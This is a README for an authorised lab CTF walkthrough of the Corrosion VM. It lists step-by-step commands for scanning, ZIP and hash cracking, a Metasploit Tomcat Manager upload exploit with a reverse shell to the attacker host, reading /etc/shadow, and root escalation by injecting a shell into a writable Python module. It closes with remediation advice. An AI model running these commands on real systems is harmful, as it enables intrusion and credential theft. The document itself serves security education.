# Ethical Hacking — Corrosion CTF Walkthrough

This repository documents an authorised, lab-based ethical hacking exercise against the **Corrosion** vulnerable machine. It follows the full attack lifecycle: network discovery, service enumeration, web-content discovery, credential recovery, authenticated exploitation, lateral movement, password cracking, privilege escalation, and remediation recommendations.

> **Ethics and scope:** This work was performed in an isolated, authorised lab environment. Do not use these techniques against systems you do not own or have explicit written permission to test.

## Table of Contents

1. [Overview](#overview)
2. [Lab Setup](#lab-setup)
3. [Methodology](#methodology)
4. [Network Discovery](#network-discovery)
5. [Service Enumeration](#service-enumeration)
6. [Web Enumeration](#web-enumeration)
7. [Archive Analysis](#archive-analysis)
8. [Initial Access](#initial-access)
9. [Post-Exploitation](#post-exploitation)
10. [Lateral Movement](#lateral-movement)
11. [Password Cracking](#password-cracking)
12. [Privilege Escalation](#privilege-escalation)
13. [Findings and Remediation](#findings-and-remediation)
14. [Tools Used](#tools-used)
15. [Important Redactions](#important-redactions)

## Overview

The target was an Ubuntu-based virtual machine running SSH, Apache HTTP Server, and Apache Tomcat. The attack path involved discovering an exposed backup archive, cracking its password, recovering Tomcat Manager credentials, deploying a malicious web application through Tomcat Manager, obtaining an initial shell, reading a password hash from `/etc/shadow`, cracking it with John the Ripper, and escalating privileges through a misconfigured `sudo` rule.

### Attack Chain

```text
Network scan
        │
        ▼
Service enumeration (SSH, HTTP, Tomcat)
        │
        ▼
Directory brute-force
        │
        ▼
Exposed backup.zip
        │
        ▼
ZIP password cracking
        │
        ▼
Tomcat credentials recovered
        │
        ▼
Authenticated Tomcat Manager exploitation
        │
        ▼
Reverse shell as tomcat
        │
        ▼
User flag obtained
        │
        ▼
SSH access as jaye
        │
        ▼
Randy’s password hash exposed through /etc/shadow
        │
        ▼
Hash cracked using John the Ripper
        │
        ▼
SSH access as randy
        │
        ▼
Sudo misconfiguration exploited
        │
        ▼
Root shell and root flag obtained
```

## Lab Setup

| Component | Details |
|---|---|
| Attacker machine | Kali Linux |
| Target machine | Corrosion — Ubuntu-based vulnerable VM |
| Network | Isolated local virtual network |
| Target IP | `192.168.59.153` |
| Attacker IP | `192.168.59.133` |
| Services identified | SSH (22), Apache HTTP (80), Apache Tomcat (8080) |

## Methodology

The assessment followed a structured penetration-testing methodology:

1. **Reconnaissance** — Identify live hosts and network configuration.
2. **Enumeration** — Identify open ports, running services, versions, and web content.
3. **Vulnerability discovery** — Look for exposed files, weak credentials, and insecure configurations.
4. **Exploitation** — Use confirmed weaknesses to obtain an initial foothold.
5. **Post-exploitation** — Enumerate the compromised system and locate user-level information.
6. **Lateral movement** — Move from one user account to another where permissions permit.
7. **Credential attacks** — Recover and crack password hashes to obtain additional access.
8. **Privilege escalation** — Identify misconfigurations that permit elevated access.
9. **Reporting** — Document findings, impact, and practical remediations.

## Network Discovery

### Confirming the Attacker IP

The first step was to confirm the attacker machine’s network interface and IP address.

```bash
ip a
```

**What it does:**  
`ip a` displays all network interfaces, their IP addresses, MAC addresses, and interface state.

**Why it was used:**  
Before scanning, I needed to confirm that Kali was connected to the intended isolated lab network and identify the correct interface, `eth0`.

![Network interface confirmation](screenshots/01-network-interface.png)

**Caption:** Kali Linux network configuration showing `eth0` with the attacker IP address `192.168.59.133`.

### ARP Network Scan

```bash
sudo arp-scan --localnet
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `sudo` | Runs the command with elevated privileges, required to send and receive raw ARP packets |
| `arp-scan` | Sends ARP requests to discover devices on the local network |
| `--localnet` | Automatically scans the subnet connected to the active network interface |

**Why it was used:**  
ARP scanning is a fast way to discover live hosts on a local subnet. It identifies devices by their IP and MAC addresses without performing a full TCP port scan.

![ARP network discovery](screenshots/02-arp-scan.png)

**Caption:** `arp-scan` identifying the target host at `192.168.59.153` on the isolated lab network.

### Result

The scan identified the target at:

```text
192.168.59.153
```

This IP address was selected for deeper service enumeration.

## Service Enumeration

### Aggressive Nmap Scan

```bash
nmap -A 192.168.59.153
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `nmap` | Network scanning and service-enumeration tool |
| `-A` | Enables aggressive scanning: OS detection, version detection, script scanning, and traceroute |
| `192.168.59.153` | The target IP address |

**Why it was used:**  
The `-A` option provides a broad initial picture of the target. It helps identify open ports, service versions, operating-system details, and potential attack surface.

![Nmap service enumeration](screenshots/03-nmap-aggressive-scan.png)

**Caption:** Nmap identifying SSH on port 22, Apache HTTP on port 80, and Apache Tomcat on port 8080.

### Findings

| Port | Service | Version | Security relevance |
|---|---|---|---|
| 22 | SSH | OpenSSH 8.2p1 | Potential remote-access service |
| 80 | HTTP | Apache httpd 2.4.41 | Default Apache page was exposed |
| 8080 | HTTP | Apache Tomcat 9.0.53 | Tomcat Manager became the main exploitation route |

The Apache default page on port 80 indicated that the web server was installed but not fully configured. Port 8080 exposed Apache Tomcat, which was investigated further.

![Apache default page](screenshots/04-apache-default-page.png)

**Caption:** Apache HTTP Server default page, indicating a default or unconfigured web installation.

![Apache Tomcat page](screenshots/05-tomcat-homepage.png)

**Caption:** Apache Tomcat homepage on port 8080, exposing management links and version information.

## Web Enumeration

### Directory Brute-Forcing with DIRB

```bash
dirb http://192.168.59.153:8080 -X .zip,.php,.txt
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `dirb` | Web-content discovery tool that requests possible URLs and records valid responses |
| `http://192.168.59.153:8080` | Base URL of the Tomcat service |
| `-X` | Specifies file extensions to append to each word-list entry |
| `.zip,.php,.txt` | Tests for backup archives, PHP files, and text files |

**Why it was used:**  
Default pages often reveal little information. DIRB was used to discover hidden or non-linked files, particularly backup archives that may contain sensitive configuration data.

![DIRB web enumeration](screenshots/06-dirb-backup-discovery.png)

**Caption:** DIRB discovering an exposed `backup.zip` archive on the Tomcat service.

### Finding

DIRB discovered:

```text
http://192.168.59.153:8080/backup.zip
```

The archive returned an HTTP `200` response, meaning it was publicly accessible. This was a significant finding because backup files can expose configuration files, credentials, or source code.

## Archive Analysis

### Downloading the Backup

The archive was downloaded and inspected locally.

![Downloaded backup archive](screenshots/07-backup-download.png)

**Caption:** `backup.zip` downloaded from the exposed Tomcat web directory.

![Backup archive contents](screenshots/08-backup-archive-contents.png)

**Caption:** The archive contained Tomcat configuration files, including `tomcat-users.xml`.

### Password Cracking

```bash
sudo apt install fcrackzip
fcrackzip -D -p /usr/share/wordlists/rockyou.txt -u backup.zip
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `sudo apt install fcrackzip` | Installs the ZIP password-cracking utility |
| `fcrackzip` | Attempts to recover the password of a password-protected ZIP archive |
| `-D` | Uses dictionary mode |
| `-p /usr/share/wordlists/rockyou.txt` | Specifies the password word list |
| `-u` | Unzips the archive once the correct password is found |
| `backup.zip` | Target archive |

**Why it was used:**  
The archive was password protected. A dictionary attack was appropriate because the password was likely to be a common or human-chosen password.

![ZIP password cracking](screenshots/09-fcrackzip-password-crack.png)

**Caption:** `fcrackzip` successfully recovering the archive password using the RockYou word list.

> **Security note:** The recovered password has been redacted from this README. In a real assessment, credentials should be stored securely and shared only with the authorised system owner.

### Extracting the Archive

```bash
unzip backup.zip
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `unzip` | Extracts files from a ZIP archive |
| `backup.zip` | The target archive |

**Why it was used:**  
After recovering the password, the archive was extracted to inspect its contents for credentials and configuration information.

![Archive extraction](screenshots/10-unzip-backup.png)

**Caption:** Extracting the Tomcat configuration files from the recovered archive.

### Credential Discovery

```bash
cat tomcat-users.xml
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `cat` | Prints the contents of a file to the terminal |
| `tomcat-users.xml` | Tomcat user and role configuration file |

**Why it was used:**  
Tomcat user configuration files can contain usernames, passwords, and role assignments. This file revealed valid Tomcat Manager credentials.

![Tomcat credentials discovered](screenshots/11-tomcat-users-xml.png)

**Caption:** `tomcat-users.xml` revealing Tomcat Manager credentials and privileged role assignments.

### Finding

The configuration file exposed users with the following roles:

- `manager-gui`
- `admin-gui`

These roles allowed access to the Tomcat Manager application, which can deploy and remove web applications.

## Initial Access

### Metasploit Tomcat Manager Exploit

```bash
msfconsole
search tomcat_mgr_upload
use exploit/multi/http/tomcat_mgr_upload
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `msfconsole` | Opens the Metasploit Framework console |
| `search tomcat_mgr_upload` | Searches for modules related to Tomcat Manager upload exploitation |
| `use exploit/multi/http/tomcat_mgr_upload` | Selects the Tomcat Manager authenticated upload exploit |

**Why it was used:**  
The recovered credentials provided access to Tomcat Manager. This module abuses that access by uploading and deploying a malicious Java web application, resulting in remote code execution.

![Metasploit module selection](screenshots/12-metasploit-module-search.png)

**Caption:** Searching Metasploit for the Apache Tomcat Manager authenticated upload exploit.

### Exploit Configuration

```bash
set RHOSTS 192.168.59.153
set RPORT 8080
set HTTPUsername admin
set HTTPPassword [REDACTED]
set LHOST 192.168.59.133
set LPORT 4444
run
```

**Command breakdown**

| Option | Purpose |
|---|---|
| `RHOSTS` | Target IP address |
| `RPORT` | Target port, in this case Tomcat on port 8080 |
| `HTTPUsername` | Tomcat Manager username recovered from the configuration file |
| `HTTPPassword` | Tomcat Manager password recovered from the configuration file |
| `LHOST` | Attacker IP address for the reverse connection |
| `LPORT` | Local port that listens for the incoming reverse shell |
| `run` | Executes the configured exploit |

**Why it was used:**  
The exploit authenticated to Tomcat Manager, uploaded a malicious WAR file, deployed it, triggered execution, and established a Meterpreter session back to Kali.

![Metasploit exploit options](screenshots/13-metasploit-options.png)

**Caption:** Configuring the Tomcat Manager exploit with the target, credentials, and reverse-shell listener.

![Meterpreter session established](screenshots/14-meterpreter-session.png)

**Caption:** Successful exploitation resulting in a Meterpreter session from the target back to the Kali attacker machine.

### Result

A Meterpreter session was established as the `tomcat` user.

```text
meterpreter >
```

This confirmed initial access to the target system.

## Post-Exploitation

### Upgrading to an Interactive Shell

```bash
shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

**Command breakdown**

| Command | Purpose |
|---|---|
| `shell` | Drops from Meterpreter into a standard system shell |
| `python3 -c 'import pty; pty.spawn("/bin/bash")'` | Uses Python’s `pty` module to spawn a more interactive Bash shell |

**Why it was used:**  
The initial shell may be limited or non-interactive. Spawning a PTY makes it easier to run commands, use tab completion, and interact with programs that expect a terminal.

![Interactive shell upgrade](screenshots/15-interactive-shell.png)

**Caption:** Upgrading the limited shell into a more interactive Bash environment.

### User Enumeration

```bash
ls -l /home
cd /home/randy
ls -l
cat user.txt
cat note.txt
```

**Command breakdown**

| Command | Purpose |
|---|---|
| `ls -l /home` | Lists user home directories and their permissions |
| `cd /home/randy` | Moves into Randy’s home directory |
| `ls -l` | Lists files, permissions, ownership, and sizes |
| `cat user.txt` | Reads the user flag file |
| `cat note.txt` | Reads a potentially useful note left in the user directory |

**Why it was used:**  
After gaining a foothold, the next objective was to enumerate user accounts, files, permissions, and potential privilege-escalation opportunities.

![User flag discovery](screenshots/16-user-flag.png)

**Caption:** Locating and reading the user flag from Randy’s home directory.

![User note discovery](screenshots/17-user-note.png)

**Caption:** A note in Randy’s home directory revealing that permissions on the home directory had been changed.

### Finding

The user flag was recovered from:

```text
/home/randy/user.txt
```

The flag value has been redacted in this README.

## Lateral Movement

### SSH Access as Jaye

After obtaining an initial shell as the `tomcat` user, the `/home` directory revealed two additional users: `jaye` and `randy`. The `jaye` account was then accessed over SSH.

```bash
ssh jaye@192.168.59.153
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `ssh` | Opens an encrypted remote-shell connection |
| `jaye@192.168.59.153` | Connects to the target as the user `jaye` |
| `192.168.59.153` | Target machine IP address |

**Why it was used:**  
The initial Tomcat foothold allowed enumeration of other user accounts. SSH access as `jaye` provided a new user context and access to files that were not available to the `tomcat` user.

![SSH access as jaye](screenshots/18-ssh-jaye.png)

**Caption:** Establishing an SSH session as the `jaye` user on the target machine.

### Exploring Jaye’s Files

```bash
cd ~/Files
ls
```

**Command breakdown**

| Command | Purpose |
|---|---|
| `cd ~/Files` | Moves into Jaye’s `Files` directory |
| `ls` | Lists the files and folders in the current directory |

**Why it was used:**  
After gaining access as `jaye`, the home directory was enumerated for unusual files, scripts, notes, or privilege-escalation opportunities. A file named `look` was identified as potentially interesting.

![Jaye Files directory](screenshots/19-jaye-files-directory.png)

**Caption:** Enumerating Jaye’s `Files` directory and identifying the `look` binary.

### Reading the Shadow File

```bash
./look '' /etc/shadow
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `./look` | Executes the `look` binary located in the current directory |
| `''` | Provides an empty search string |
| `/etc/shadow` | Specifies the file that `look` should read |

**Why it was used:**  
The `look` binary appeared to accept a file path as an argument. By supplying `/etc/shadow`, it was possible to read password hashes that would normally be restricted to root or privileged system accounts.

![Randy hash discovered](screenshots/20-shadow-file-randy-hash.png)

**Caption:** Using the `look` binary to read `/etc/shadow` and identify Randy’s password hash.

### Finding

The command exposed password hashes from `/etc/shadow`. The important result was **Randy’s password hash**, which could potentially be cracked offline.

> **Security note:** The full hash has been redacted from this README. Password hashes should never be published publicly.

## Password Cracking

### Saving the Hash

```bash
nano hash.txt
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `nano` | Opens a terminal-based text editor |
| `hash.txt` | Creates or opens a file named `hash.txt` |

**Why it was used:**  
Randy’s password hash was copied from the `/etc/shadow` output and pasted into `hash.txt`. John the Ripper requires the hash to be stored in a file before it can attempt to crack it.

![Saving hash to file](screenshots/21-nano-hash-file.png)

**Caption:** Creating `hash.txt` with `nano` and pasting Randy’s password hash for offline cracking.

### Verifying the File

```bash
cat hash.txt
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `cat` | Prints the contents of a file to the terminal |
| `hash.txt` | The file containing Randy’s password hash |

**Why it was used:**  
Before starting the cracking process, `cat` was used to confirm that the hash had been copied correctly and that the file contained the expected entry.

![Hash file verification](screenshots/22-cat-hash-file.png)

**Caption:** Using `cat` to verify that Randy’s password hash was saved correctly in `hash.txt`.

### Cracking the Hash with John

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `john` | Runs John the Ripper, a password-cracking tool |
| `--wordlist=` | Tells John to use a dictionary attack |
| `/usr/share/wordlists/rockyou.txt` | Specifies the RockYou password word list |
| `hash.txt` | The file containing the password hash to crack |

**Why it was used:**  
The hash was in a format supported by John the Ripper. A dictionary attack against the RockYou word list was chosen because the password was likely to be a common or human-chosen password.

![John cracking the hash](screenshots/23-john-password-cracking.png)

**Caption:** John the Ripper attempting to crack Randy’s password hash using the RockYou word list.

### Result

John the Ripper successfully recovered Randy’s plaintext password after **1 hour and 13 minutes**.

```text
password recovered: [REDACTED]
```

> **Security note:** The recovered password has been redacted. Do not publish recovered passwords, hashes, or flags in a public repository.

![John password recovered](screenshots/24-john-password-recovered.png)

**Caption:** John the Ripper successfully recovering Randy’s password after 1 hour and 13 minutes.

### SSH Access as Randy

```bash
ssh randy@192.168.59.153
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `ssh` | Opens an encrypted remote-shell connection |
| `randy@192.168.59.153` | Connects to the target as the user `randy` |

**Why it was used:**  
The password recovered by John the Ripper was used to authenticate to Randy’s SSH account. This provided a new user context with different permissions and potential access to privilege-escalation paths.

![SSH access as randy](screenshots/25-ssh-randy.png)

**Caption:** Using the password recovered by John the Ripper to establish an SSH session as Randy.

### Testing Sudo Access

```bash
sudo su
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `sudo` | Attempts to execute a command with elevated privileges |
| `su` | Switches user, normally to root when no username is specified |

**Why it was used:**  
This tested whether Randy could directly become root. The system rejected the attempt, showing that Randy’s sudo permissions were restricted.

![Sudo restriction](screenshots/26-sudo-restriction.png)

**Caption:** Randy was unable to use `sudo su` directly, indicating restricted sudo privileges.

## Privilege Escalation

### Identifying a Sudo-Allowed Script

```bash
cat randombase64.py
locate base64
ls -l /usr/lib/python3.8/base64.py
```

**Command breakdown**

| Command | Purpose |
|---|---|
| `cat randombase64.py` | Reads the Python script in Randy’s home directory |
| `locate base64` | Searches the filesystem for files containing `base64` in their name |
| `ls -l /usr/lib/python3.8/base64.py` | Checks the permissions of the Python `base64` module |

**Why it was used:**  
The script imported Python’s `base64` module. If Randy could execute the script with `sudo`, and the imported module was writable, it might be possible to inject Python code that would execute with root privileges.

![Sudo script discovery](screenshots/27-sudo-script-discovery.png)

**Caption:** Examining `randombase64.py` and identifying a writable Python module that could be abused for privilege escalation.

### Python Module Modification

```bash
nano /usr/lib/python3.8/base64.py
```

The following lines were added to the writable module:

```python
import os
os.system("/bin/bash")
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `nano` | Opens the Python module in a terminal-based text editor |
| `/usr/lib/python3.8/base64.py` | The writable Python module imported by the sudo-allowed script |
| `import os` | Imports Python’s operating-system module |
| `os.system("/bin/bash")` | Executes a Bash shell when the module is imported |

**Why this worked:**  
The `base64.py` module was writable by Randy. Because the sudo rule allowed Randy to execute the Python script as root, the imported module was also executed with root privileges.

![Python module modification](screenshots/28-python-module-modification.png)

**Caption:** Modifying the writable Python module to execute a root shell when imported by the sudo-allowed script.

### Escalating to Root

```bash
sudo /usr/bin/python3.8 /home/randy/randombase64.py
```

**Command breakdown**

| Part | Purpose |
|---|---|
| `sudo` | Executes the command with elevated privileges |
| `/usr/bin/python3.8` | Python interpreter permitted by the sudo rule |
| `/home/randy/randombase64.py` | User-controlled Python script executed by Python |
| Imported `base64` module | Executes the injected command with root privileges |

**Why it was used:**  
The sudo rule trusted the Python interpreter but did not sufficiently restrict the modules Python could load. By modifying a writable module imported by the allowed script, arbitrary commands could be executed as root.

![Root shell obtained](screenshots/29-root-shell.png)

**Caption:** Exploiting the writable Python module and sudo configuration to obtain a root shell.

### Root Flag

```bash
cd /root
cat root.txt
```

**Command breakdown**

| Command | Purpose |
|---|---|
| `cd /root` | Moves into the root user’s home directory |
| `cat root.txt` | Reads the root flag |

![Root flag](screenshots/30-root-flag.png)

**Caption:** Reading the root flag after obtaining root-level access.

### Finding

The root flag was recovered from:

```text
/root/root.txt
```

The flag value has been redacted in this README.

## Findings and Remediation

| Finding | Impact | Recommended Remediation |
|---|---|---|
| Exposed `backup.zip` archive | Sensitive configuration and credentials could be downloaded by unauthenticated users | Remove backup files from web-accessible directories; restrict access using authentication and permissions |
| Weak archive password | The ZIP archive password was recovered through a dictionary attack | Use strong, unique passwords; avoid reusing passwords; store archives securely |
| Credentials stored in `tomcat-users.xml` | Tomcat Manager credentials were exposed in a downloadable backup | Do not store plaintext credentials in accessible backups; use a secrets manager and rotate exposed credentials |
| Tomcat Manager exposed | Authenticated users could deploy malicious applications | Restrict Manager access by IP, require strong authentication, disable it if unused, and monitor deployment activity |
| `/etc/shadow` readable through `look` | Randy’s password hash was exposed and could be cracked offline | Review file permissions, restrict access to `/etc/shadow`, and audit unusual binaries or scripts |
| Weak Randy password | The password hash was cracked using John the Ripper and the RockYou word list | Enforce strong password policies, use multi-factor authentication where possible, and rotate compromised credentials |
| Writable Python module | A user-writable module could be modified and executed with root privileges | Correct ownership and permissions on system Python files; restrict writable paths |
| Unsafe sudo rule | Randy could execute a user-controlled Python script as root | Restrict sudo to specific trusted binaries and arguments; avoid allowing scripts in user-controlled directories |

## Tools Used

| Tool | Purpose |
|---|---|
| `ip` | Network-interface and IP-address confirmation |
| `arp-scan` | Local-network host discovery |
| `nmap` | Port scanning, service detection, version detection, and OS detection |
| `dirb` | Web-directory and file brute-forcing |
| `fcrackzip` | ZIP archive password cracking |
| `unzip` | Archive extraction |
| `cat` | Reading files |
| `ssh` | Remote access to user accounts |
| `Metasploit Framework` | Tomcat Manager exploitation and reverse-shell handling |
| `Meterpreter` | Post-exploitation access and shell upgrade |
| `nano` | Creating the hash file and modifying the writable Python module |
| `John the Ripper` | Cracking Randy’s password hash |

## Key Takeaways

- Backup files should never be left in publicly accessible web directories.
- Credentials must not be stored in plaintext within downloadable configuration archives.
- Tomcat Manager should be tightly restricted, monitored, and disabled when not required.
- File permissions must be reviewed carefully, especially for sensitive files such as `/etc/shadow`.
- Weak passwords can be recovered offline when password hashes are exposed.
- Sudo rules should follow the principle of least privilege and avoid permitting execution of user-controlled scripts.
- Regular patching, configuration reviews, and credential rotation reduce the likelihood of similar attack paths.

## Important Redactions

Before uploading, blur or crop these items from every screenshot:

- The recovered ZIP password.
- The Tomcat Manager password.
- Randy’s password hash from `/etc/shadow`.
- The password recovered by John the Ripper.
- The user flag and root flag values.
- Any private IP addresses if you do not want them public; otherwise, lab-only addresses such as `192.168.59.x` are generally acceptable.
- Your Kali hostname, username, or any personal information visible in terminal titles.

## Disclaimer

This repository is intended for educational and defensive-security purposes only. All testing was conducted in an authorised lab environment. Do not apply these techniques to systems without explicit permission from the owner.
